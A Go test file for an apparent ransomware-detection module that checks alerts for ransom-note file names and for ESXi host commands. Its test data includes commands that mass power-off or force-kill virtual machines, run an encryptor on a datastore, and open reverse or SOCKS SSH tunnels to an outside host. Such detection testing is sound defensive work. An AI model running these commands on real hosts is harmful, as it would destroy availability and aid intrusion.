package ransomware

import (
	"fmt"
	"slices"
	"testing"

	"github.com/rs/zerolog"

	"github.com/1sec-project/1sec/internal/core"
)

func alertsOf(t *testing.T, events ...*core.SecurityEvent) []string {
	t.Helper()
	pipeline := core.NewAlertPipeline(zerolog.Nop(), 1000)
	var got []string
	pipeline.AddHandler(func(a *core.Alert) { got = append(got, a.Severity.String()+" "+a.Type) })
	m := New()
	if err := m.Start(t.Context(), nil, pipeline, core.DefaultConfig()); err != nil {
		t.Fatal(err)
	}
	for _, e := range events {
		if err := m.HandleEvent(e); err != nil {
			t.Fatal(err)
		}
	}
	_ = m.Stop()
	return got
}

func event(kind string, details map[string]any) *core.SecurityEvent {
	e := core.NewSecurityEvent("test", kind, core.SeverityInfo, "")
	e.SourceIP, e.Details = "10.0.0.5", details
	return e
}

func TestOrdinaryReadmeIsNoRansomNote(t *testing.T) {
	for path, want := range map[string]bool{
		"/usr/share/doc/foo/readme.txt":         false,
		`C:\Program Files\7-Zip\readme.txt`:     false,
		"/srv/ransomware-course/week1/list.txt": false,
		"/srv/www/docs/warning.html":            false,
		"/home/ann/HOW_TO_DECRYPT.txt":          true,
		`C:\Users\ann\_readme.txt`:              true,
		"/home/ann/How To Restore Files.txt":    true,
	} {
		if got := alertsOf(t, event("file_created", map[string]any{"path": path})); slices.Contains(got, "CRITICAL ransom_note") != want {
			t.Errorf("%s: %v", path, got)
		}
	}
	// The same plain name is a note once files are being encrypted.
	got := alertsOf(t, event("file_renamed", map[string]any{"path": "/srv/a.docx", "new_path": "/srv/a.docx.lockbit", "process_name": "x"}),
		event("file_created", map[string]any{"path": "/srv/readme.txt"}))
	if !slices.Contains(got, "CRITICAL ransom_note") {
		t.Errorf("note beside encrypted files: %v", got)
	}
	var many []*core.SecurityEvent
	for i := range 40 {
		many = append(many, event("file_created", map[string]any{"path": fmt.Sprintf("/srv/%d/README.txt", i)}))
	}
	if got := alertsOf(t, many...); len(got) != 1 || got[0] != "MEDIUM ransom_note" {
		t.Errorf("same note in many folders: %v", got)
	}
}

func TestVirtualMachineHostCommands(t *testing.T) {
	for line, want := range map[string]string{
		`for i in $(vim-cmd vmsvc/getallvms | awk '{print $1}'); do vim-cmd vmsvc/power.off $i; done`: "CRITICAL vm_power_off",
		`esxcli vm process list | awk '{print $3}' | xargs -n1 esxcli vm process kill -t force -w`:    "CRITICAL vm_power_off",
		`esxcli vm process list | awk -F "," '{system("esxcli vm process kill --type=force -w "$1)}'`: "CRITICAL vm_power_off",
		`esxcli vm process kill --type=force --world-id=12345`:                                        "LOW vm_power_off",
		`./ghettoVCB.sh -f /vmfs/volumes/backup/vms.txt`:                                              "MEDIUM esxi_ransomware",
		`./encrypt /vmfs/volumes/ds1 15`:                                                              "CRITICAL esxi_ransomware",
		`/tmp/run.sh /vmfs/volumes/ds1`:                                                               "CRITICAL esxi_ransomware",
		`ssh backup01 ls -lR /vmfs/volumes`:                                                           "",
		`ssh -i key -p 2222 -R 8080:localhost:80 root@198.51.100.7`:                                   "CRITICAL esxi_ssh_tunnel",
		`ssh root@198.51.100.7 -N -D 1080`:                                                            "CRITICAL esxi_ssh_tunnel",
		`ssh -fND 1080 root@198.51.100.7`:                                                             "CRITICAL esxi_ssh_tunnel",
	} {
		got := alertsOf(t, event("esxi_command", map[string]any{"command_line": line}))
		if len(got) > 1 || want == "" && len(got) != 0 || want != "" && (len(got) != 1 || got[0] != want) {
			t.Errorf("%s: %v, want %q", line, got, want)
		}
	}
}
